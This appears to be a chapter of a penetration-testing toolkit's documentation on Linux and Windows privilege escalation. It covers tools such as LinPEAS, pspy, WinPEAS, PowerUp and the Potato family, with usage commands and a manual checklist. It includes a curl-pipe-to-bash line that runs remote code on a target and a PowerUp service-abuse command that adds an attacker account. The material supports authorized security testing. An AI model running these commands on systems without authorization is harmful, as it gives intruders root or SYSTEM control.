# 14. Privilege Escalation

You have a foothold — now go from `www-data`/`user` to root/SYSTEM.
Installed by `install.sh` category `privesc` (Windows binaries arrive via `ad`).

## Linux

### LinPEAS `[CORE]`
The full automatic privilege-escalation checklist: SUIDs, sudo rights, cron jobs, writable configs, container escapes, CVE hints — colorized.

```bash
linpeas.sh -a                          # everything
linpeas.sh -s                          # superfast (no slow checks)
curl -L https://get.peass.ng | bash    # alternative one-liner on target
```
*Install:* GitHub release → `linpeas.sh` in `~/.local/bin`.

### LinEnum `[CORE]`
The classic enumeration script — smaller, faster, quieter than LinPEAS.

```bash
bash LinEnum.sh -t                     # thorough mode
```
*Install:* clone → `linenum.sh` launcher.

### pspy `[CORE]`
Watch processes and cron jobs in real time **without root** — catches scheduled tasks running as root with writable scripts.

```bash
pspy64                                 # let it run for a few minutes
pspy64 -p -i 1000                      # processes + intervals
```
*Install:* GitHub release → `pspy64`.

| Tool | Purpose | Notes |
|---|---|---|
| **linux-exploit-suggester (1 & 2)** | Kernel exploit suggestions | `les.sh` launcher installed |
| **unix-privesc-check** | Automated misconfig checks | clone |
| **SUID3NUM** | SUID binary analysis | flags known-abusable SUIDs |
| **traitor** | Auto-PE via known vectors | spawns root shell if any vector applies: `traitor -a` |
| **BeRoot** | Linux/Windows PE checks | clone |
| **GTFOBins (web)** | Misuse legit binaries for PE | https://gtfobins.github.io — check every SUID/sudo binary you find |

## Windows

### WinPEAS `[CORE]`
Windows edition of PEAS: services, scheduled tasks, AlwaysInstallElevated, unquoted paths, credentials in registry, token privileges.

```powershell
.\winPEASx64.exe quiet cmd searchfast    # fast mode
```
*Install:* release binary → `~/pentest-tools/windows/winPEASx64.exe`.

### Seatbelt `[CORE]`
Comprehensive host enumeration in C# — the data-gathering half of Windows privesc.

```powershell
.\Seatbelt.exe -group=all
.\Seatbelt.exe -group=misc TokenPrivileges ScheduledTasks
```
*Install:* release binary → `~/pentest-tools/windows/Seatbelt.exe`.

### PowerUp `[CORE]`
PowerShell privesc checks + abuse functions: finds misconfigurations **and** can exploit many of them.

```powershell
Import-Module .\PowerUp.ps1
Invoke-AllChecks
Invoke-ServiceAbuse -Name 'VulnerableSvc' -UserName 'corp\attacker'
```
*Install:* `PowerUp.ps1` downloaded to `~/pentest-tools/windows/` (+ full PowerSploit clone).

| Tool | Purpose | Notes |
|---|---|---|
| **windows-exploit-suggester / Watson** | Kernel exploit suggestions | match patch level → missing KBs |
| **PrintSpoofer / JuicyPotato / GodPotato** | "Potato" family: token manipulation PE | pick by OS version & privileges |
| **SharpUp** | C# port of PowerUp | single binary |
| **BeRoot** | Windows PE checks | clone |

## Mental checklist (works with or without tools)

**Linux:** `sudo -l` · SUID (`find / -perm -4000 2>/dev/null`) · crontabs (`pspy`) · writable service scripts · PATH hijacking · kernel version vs CVEs · capabilities (`getcap -r / 2>/dev/null`) · docker socket.

**Windows:** `whoami /priv` (SeImpersonate → potato) · unquoted service paths · writable services/binaries · AlwaysInstallElevated · scheduled tasks · stored creds (`cmdkey /list`, registry) · kernel build vs CVEs.
